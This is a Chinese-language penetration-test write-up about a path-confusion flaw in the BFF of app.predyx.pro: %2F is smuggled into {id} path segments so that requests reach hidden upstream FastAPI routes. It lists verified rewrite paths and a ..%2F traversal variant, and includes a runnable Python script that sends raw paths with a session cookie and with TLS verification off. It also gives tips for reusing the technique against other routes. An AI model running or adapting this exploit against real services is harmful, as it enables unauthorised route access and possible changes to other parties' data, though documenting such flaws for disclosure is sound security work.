# predyx BFF：路径参数 {id} 未做段内编码 → %2F 透传改写上游 FastAPI 路由

## 一句话
BFF 把 `/api/<svc>/.../{id}` 里的 `{id}` 直接拼进上游 URL，**从不做段内 percent-encode**。
客户端在 id 里塞 `%2F`，上游 FastAPI 解码成 `/`，于是请求落到「同一前缀下的其它子路由」——
返回的是**路由命中语义**（405 Method Not Allowed / 422 参数缺失），而不是 id 语义的 404/400。

## 前置条件
- 任意有效 `predyx_session`（普通用户 A 即可，无需余额/持仓）。
- 头：`Origin: https://app.predyx.pro`（缺失 → 403 CSRF_ORIGIN_REJECTED）、
  `Referer: https://app.predyx.pro/portfolio`、写操作带 `Content-Type: application/json`。
- **`%2F` 必须原样发出**：`curl --path-as-is`，或 python `http.client` 直接给 raw path；
  `curl -L`、部分 requests/代理会把它重编码成 `%252F` 或直接解码，导致全阴性。
- 直连（有记录/mitm 代理时 `--noproxy '*'`），只发 GET / 无害 PATCH，串行 ≥2s。

## 判据（核心：读上游错误体，不读外层状态码）
BFF 把上游失败包成 `{"error":{"code":"UPSTREAM_ERROR",...,"details":{"upstreamStatus":<n>,"upstreamBody":{...}}}}`，
外层常是 404。**只有 `details.upstreamStatus` 才是真相**。

| 现象 | 含义 |
| --- | --- |
| 外层 404 + `upstreamStatus=404` + `detail.error=operation_not_found` | 基线：id 被当成整体，路由正常 |
| 外层 404 + `upstreamStatus=405` + `detail="Method Not Allowed"` | ✅ 改写成功：命中了同前缀的子路由，只是该子路由不允许此方法 |
| `upstreamStatus=422` + `detail="missing X-User-Id header"` / `loc=[path,...]` | ✅ 改写成功：路由命中，参数形状不对 |
| `upstreamStatus=400` + 业务文案（如 `stop-loss not found`） | handler 做了单段编码/本地校验，未改写 |
| 外层 404 且无 `details` | 变体被 BFF 层直接拒绝，或该 handler 先 encode 了路径 |

## 已验证的改写点
```
GET   /api/wallet/operations/<uuid>%2Freconcile-bridge-status   → 上游 405（子路由仅 POST）
PATCH /api/trading/stop-losses/<uuid>%2Fcancel                  → 上游 405（基线 400 stop-loss not found）
GET   /api/share/snapshot/<uuid>%2Fanalytics                    → 上游 422 missing X-User-Id
      /api/share/snapshot/<uuid>%2Fevents | %2Fvisibility       → 上游 405
GET   /api/copytrading/<段>/{id}%2Fpause | %2Fresume            → 上游 405
      /api/copytrading/<段>/{id}%2Fexecutions                   → 上游 404 "<...> not found"（路由命中，id 层）
```
> copytrading 的段名在不同构建/脱敏材料里写法不一，打之前从 BFF 前端 bundle 或 `/api/copytrading/*` 的
> 正常调用里取**真实段名**，不要照抄占位。

### 点段归一（trading handler 的另一条路）
trading handler 会像 URL join 一样消解 `..` 段，可在 `/trading/` 前缀内自由改写：
```
PATCH /api/trading/stop-losses/..%2Fstop-losses/<uuid>            → 400 "stop-loss not found"
PATCH /api/trading/stop-losses/..%2F..%2Fstop-losses              → 405
PATCH /api/trading/stop-losses/..%2F..%2Fstop-losses%2Fcancel     → 422 uuid_parsing loc=[path, stop_loss_id]
```
借这条通道还探得 GET-only 的 `/trading/positions`、`/trading/orders`（PATCH 打到即 405）。

## 一键脚本（raw path，避免客户端归一化）
```python
#!/usr/bin/env python3
# predyx_bff_path_confusion.py  <predyx_session>
import http.client, json, ssl, sys, time

HOST = "app.predyx.pro"
SESS = sys.argv[1]
UUID = "11111111-1111-1111-1111-111111111111"

def req(method, raw_path, body=None):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE   # 直连原始 IP 调试时用
    c = http.client.HTTPSConnection(HOST, 443, context=ctx, timeout=20)
    h = {"Cookie": f"predyx_session={SESS}",
         "Origin": f"https://{HOST}",
         "Referer": f"https://{HOST}/portfolio",
         "Accept": "application/json"}
    if body is not None:
        h["Content-Type"] = "application/json"
    c.request(method, raw_path, body=body, headers=h)   # raw_path 里的 %2F 原样发出
    r = c.getresponse(); data = r.read().decode("utf-8", "replace"); c.close()
    return r.status, data

def show(tag, method, path, body=None):
    st, data = req(method, path, body)
    try:
        d = json.loads(data)
        det = (d.get("error") or {}).get("details", d.get("details", {})) or {}
        print(f"[{tag}] HTTP {st} upstream={det.get('upstreamStatus')} body={str(det.get('upstreamBody'))[:120]}")
    except Exception:
        print(f"[{tag}] HTTP {st} {data[:160]}")
    time.sleep(2)

show("baseline", "GET", f"/api/wallet/operations/{UUID}")
show("wallet-path", "GET", f"/api/wallet/operations/{UUID}%2Freconcile-bridge-status")
show("trading-path", "PATCH", f"/api/trading/stop-losses/{UUID}%2Fcancel", '{"stop_price":"0.4"}')
show("share-path", "GET", f"/api/share/snapshot/{UUID}%2Fanalytics")
```

## 身份边界（本环境实测）
- BFF **剥离客户端的 `X-User-Id`**（大小写变体同样无效），被改写的路由也拿不到该头
  → share analytics 恒 `422 missing X-User-Id`。
- `/api/wallet/balance`、`/api/auth/me` 带 `X-User-Id: <B>` 仍返回 A 自己的数据
  → 客户端**不能通过路径注入选择身份**。

## 影响与限制
- 实际收益：**打破 BFF 的路由白名单**——可枚举/触达上游未在 BFF 暴露的同前缀子路由
  （`reconcile-bridge-status`、`cancel`、`analytics/events/visibility`、`pause/resume`、`positions`、`orders`）。
- 这些子路由当前多为 POST-only（回 405），且上游仍按会话身份做对象归属校验，
  **未取得数据读取或跨用户访问**，故 severity=low。
- 若上游存在同前缀的 GET 路由或归属校验缺失的写路由，即可沿同一条路直接打 —— 这是复用的价值点。
- 阴性对照（说明不是所有 handler 都漏）：POST `/api/wallet/operations/{id}(+reconcile)`、
  GET `/api/wallet/withdraw/operations/{id}/status-view`、DELETE `/api/trading/stop-losses/{id}`、
  POST `/api/trading/position-protections/{id}/cancel`、
  GET `/api/wallet/deposit-sessions/{id}/status`（本地校验 400 "Invalid deposit session id"）
  全部为上游 404 或本地 400 —— 这些 handler 做了单段编码或本地校验。

## 失败时常见原因
1. **客户端/代理归一化 `%2F`**（curl 未加 `--path-as-is`、走了 mitm 代理）→ 变体和基线同结果，假阴性。
2. **漏 `Origin` 头** → 403 CSRF_ORIGIN_REJECTED，看起来像接口不存在。
3. **只看外层 HTTP 码** → 外层恒 404，必须读 `UPSTREAM_ERROR.details.upstreamStatus`。
4. **用真实对象的 id 做 PATCH** → 子路由若是真实动作（cancel/pause），会改动目标数据；一律用随机 UUID。
5. **segment 名猜错** → 落到 SPA 兜底 404 且无 `details`，不等于「没有改写」。